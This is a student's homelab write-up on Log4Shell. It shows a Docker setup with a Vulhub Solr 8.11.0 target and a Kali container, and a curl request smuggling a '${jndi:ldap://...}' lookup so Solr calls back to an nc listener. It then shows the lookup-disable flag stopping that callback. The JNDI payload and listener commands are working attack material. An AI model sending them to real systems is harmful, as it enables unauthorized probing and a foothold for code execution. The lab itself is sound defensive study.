# Log4Shell Lab

Isolated Docker lab: two Ubuntu workstations, a Kali operator, and a known-vulnerable Apache Solr 8.11.0 target ([Vulhub](https://github.com/vulhub/vulhub)).

**Authorized homelab only.** This is not a scan of, or an attack against, any system I do not own.

This write-up covers **callback evidence** for [CVE-2021-44228](https://nvd.nist.gov/vuln/detail/CVE-2021-44228) (Log4Shell), then a **lookup-disable mitigation** so the Kali listener gets no callback. It does not demonstrate remote code execution.

---

## Purpose

Practice safe lab design: private networks, a disposable target, and an honest read of evidence.

---

## Docker environment

`docker run` with no `--network` joins Docker’s default **`bridge`**, not `h1-sandbox`. Ubuntu workstations sit on `h1-sandbox`. `attacker` and `solr-lab` share `bridge` because both were started without `--network`.

Putting Kali on `h1-sandbox` later would put the Ubuntu hosts in the same blast radius.

```mermaid
flowchart LR
  subgraph host["Docker host"]
    ui["browser :8983"]
  end
  ui -->|"-p 8983:8983"| solr

  subgraph br["bridge · default"]
    kali["attacker  172.17.0.3"]
    solr["solr-lab  172.17.0.2<br/>Solr :8983"]
  end

  subgraph sb["h1-sandbox"]
    u1["ubuntu-container"]
    u2["ubuntu-container-2"]
    u1 --- u2
  end
```

| Name | Network | Role |
| --- | --- | --- |
| `ubuntu-container` / `ubuntu-container-2` | `h1-sandbox` | Generic Linux workstations |
| `attacker` | `bridge` · **172.17.0.3** | Kali operator |
| `solr-lab` | `bridge` · **172.17.0.2** | Vulnerable Solr 8.11.0 |
| host `:8983` | publish | Browser access to Solr Admin |

IPs change if containers are recreated.

### Images

| Tool | Role |
| --- | --- |
| Docker / `bridge` / `h1-sandbox` | Isolation and addressing |
| Ubuntu 24.04 | Workstations |
| Kali (`kalilinux/kali-last-release`) | Operator |
| Solr 8.11.0 + Log4j 2.14.1 | Target + nested library |
| `curl` / `nc` | HTTP request / listen for callback |

Ubuntu:

```dockerfile
FROM ubuntu:24.04
RUN apt-get update && \
    apt-get install -y curl vim iputils-ping net-tools && \
    apt-get clean
CMD ["/bin/bash"]
```

Kali (`docker build -t kali .`):

```dockerfile
FROM kalilinux/kali-last-release:latest
ENV DEBIAN_FRONTEND=noninteractive
RUN apt update && apt upgrade -y && \
    apt install -y curl iputils-ping nmap netcat-traditional && \
    apt clean && rm -rf /var/lib/apt/lists/*
CMD ["/bin/bash"]
```

`CMD ["/bin/bash"]` is what `docker run` starts. `docker exec -it attacker /bin/bash` starts a **second** shell in an already-running container.

Visiting `http://localhost:8983` is how **I** connect. It does not tighten Docker’s listen address. `-p 8983:8983` binds every host interface; `-p 127.0.0.1:8983:8983` is loopback only. Container-to-container traffic on `bridge` does not use that publish.

### Bring-up

```bash
docker pull vulhub/solr:8.11.0
docker run -d --name solr-lab -p 8983:8983 vulhub/solr:8.11.0

docker build -t kali .
docker run -it --name attacker kali
```

Workstations stay on `h1-sandbox` (created separately). On Kali, `ip a` was missing (**`iproute2`** not installed). Address came from `hostname -I` → `172.17.0.3`. Solr was `172.17.0.2`.

---

## Simulation

```bash
TARGET=172.17.0.2
KALI=172.17.0.3

nc -lvnp 1389
curl -g -v "http://$TARGET:8983/solr/admin/cores?foo=\${jndi:ldap://$KALI:1389/x}"
```

`-g` stops curl from treating `{}` as globbing. **1389** is a lab listen port, not LDAP’s well-known **389**.

| Evidence | Means |
| --- | --- |
| `HTTP/1.1 200 OK` + `demo` core JSON | Solr answered the admin API. **Not** proof of Log4Shell. |
| `Connection #0 ... left intact` | HTTP **keep-alive** on **8983**. Still not the callback. |
| `nc`: `connect ... from 172.17.0.2` | **Solr dialed Kali:1389.** This is the proof. |
| Binary junk on `nc` | LDAP bytes hitting a dummy listener. **Not a shell.** |

---

## How it worked

The check is **two conversations**, not one:

1. **I** call Solr on **8983** (HTTP).
2. **Solr** calls me on **1389** (JNDI/LDAP callback).

```
Me  ──HTTP──►  Solr :8983     I started this  (receipt / 200)
Me  :1389  ◄──LDAP──  Solr     Solr started this  (callback)
```

Solr is a **shop**. Port **8983** is the **front counter**. Log4j is the **guestbook** in the back. Kali’s `nc` on **1389** is **my phone**, already ringing on.

I still ask a normal counter question (`/solr/admin/cores`). Hidden in that question is a note the old guestbook treats as: **“call this number.”**

- The clerk hands me a **receipt** — HTTP **200** and core JSON. Same kind of receipt as a clean visit. That is **not** the guestbook, and **not** proof of Log4Shell.
- In the back, the guestbook **picks up the shop’s phone and dials me**. `nc` shows `connect from 172.17.0.2`. **That** is the callback.

I did not send Solr a special “JNDI API.” I sent **ordinary HTTP**. Log4j saw a **JNDI lookup** in text it logged. JNDI is Java’s phone book. LDAP is one way to ask a directory for a name. Solr then became a **client** and asked **my** port 1389 for that name.

**Why this is easy to miss:** the receipt can look healthy while the shop is already calling out. Alerts that only watch HTTP errors stay quiet. You hunt **egress**, **log patterns**, and **unexpected connections**.

**What this is not**

- Not `shell://` or SSH on port **22**. JNDI speaks names like **LDAP / RMI / DNS**, not a shell URL.
- Not pasting a Java program into the Solr URL. The counter question is still “call this number.” Hostile code, if it ever ran, would be **the answer to Solr’s call**, not the HTTP query.
- Not a supply-chain *attack* (nobody planted a trojaned update). It is a **transitive dependency** bug in Log4j, which Solr already shipped.
- `nc` only proves the phone **rang**. A real attacker would run a service that **answers** LDAP automatically (sometimes called a callback or C2 listener). This lab does not build that.

The same guestbook bug can fire from anything an app **logs** (headers, usernames, search boxes), not only this Solr URL. A callback can later leak small values in the lookup, or — on some old JDKs, with a real directory answer — load code. I only proved the **call-out**.

### Direct vs transitive

The tree is **parent → child** (depth). Transitive is **under** Solr, not beside it.

```text
this lab
 └── Solr 8.11.0          direct  (I chose to run this)
      └── Log4j 2.14.1    transitive / indirect  (Solr pulled this in)
```

| Term | Meaning | Here |
| --- | --- | --- |
| **Direct dependency vulnerability** | CVE in the package I pinned | Would be a *Solr-core* bug. Not this CVE. |
| **Transitive dependency vulnerability** | CVE in something that package pulled in | **Log4Shell.** Log4j under Solr. |

OWASP name for the same idea: **vulnerable and outdated components** (A06:2021).

---

## Mitigation

Two ways to protect Log4j:

1. **Upgrade** the library to a patched release (ideal).
2. Set a **flag** that turns off the JNDI lookup feature.

Option 1 is the real fix. During the Log4Shell incident, newer Log4j builds did not exist yet, so teams used **mitigations**: a defensive setting that makes the attack much harder or stops it while you wait for a patch.

This lab uses option 2 on the **same** `vulhub/solr:8.11.0` image. The image is still old; the guestbook is told **not to call numbers** it finds in the text.

```bash
docker stop solr-lab
docker rm solr-lab

docker run -d --name solr-lab-patch -p 8983:8983 \
  -e LOG4J_FORMAT_MSG_NO_LOOKUPS=true \
  vulhub/solr:8.11.0

docker inspect -f '{{range.NetworkSettings.Networks}}{{.IPAddress}}{{end}}' solr-lab-patch
```

Inspect **after** the new container is running. Recreate assigns a new IP; `TARGET` must be that address, not the old `172.17.0.2`.

`-e LOG4J_FORMAT_MSG_NO_LOOKUPS=true` is the Log4j 2.10–2.14.1 environment switch: **do not interpret `${jndi:...}` lookups**. Same setting can be baked into a Solr image instead of passing `-e` every run:

```dockerfile
FROM vulhub/solr:8.11.0
ENV LOG4J_FORMAT_MSG_NO_LOOKUPS=true
```

Build and run that image as `solr-lab-patch`. It must be the **Solr** Dockerfile, not Kali or Ubuntu. `-e` is the incident hotfix (no rebuild); `ENV` in the image is the durable copy of the same flag.

From Kali, same listener and same shape of request, new Solr IP:

```bash
TARGET=<solr-lab-patch-ip>
KALI=<kali-ip>

curl -g -v "http://$TARGET:8983/solr/admin/cores?foo=\${jndi:ldap://$KALI:1389/x}"
```

After the same `curl`, Kali’s listener stayed idle — no second line, no peer IP:

```text
┌──(root㉿5d623fd562d7)-[/]
└─# nc -lvnp 1389
listening on [any] 1389 ...
```

The **JSON / HTTP 200 is the same kind of receipt** as before the flag (and as a clean `/solr/admin/cores` call). That body is the **legitimate admin API**, not “the log” and not Log4Shell exfil. The `${jndi:...}` string was a **hidden note inside that normal-looking request**.

**`nc` is what proves the hidden part failed.** Before mitigation it printed `connect ... from 172.17.0.2`. After the flag it never leaves `listening`, so Solr did not place the LDAP call and nothing came back on 1389. The shop still answers at the counter; the guestbook no longer dials.

---

## Skills

- Custom Kali image, named containers, default `bridge` vs `h1-sandbox`
- Callback evidence vs a healthy HTTP 200
- Log4Shell as a **transitive** Log4j CVE, not a direct Solr bug and not proven RCE
- Mitigation with `LOG4J_FORMAT_MSG_NO_LOOKUPS` vs waiting for a library upgrade

## Author

**Eric Lee** · cybersecurity student / AECC Intern
University of Arkansas-Pulaski Technical College - 26'
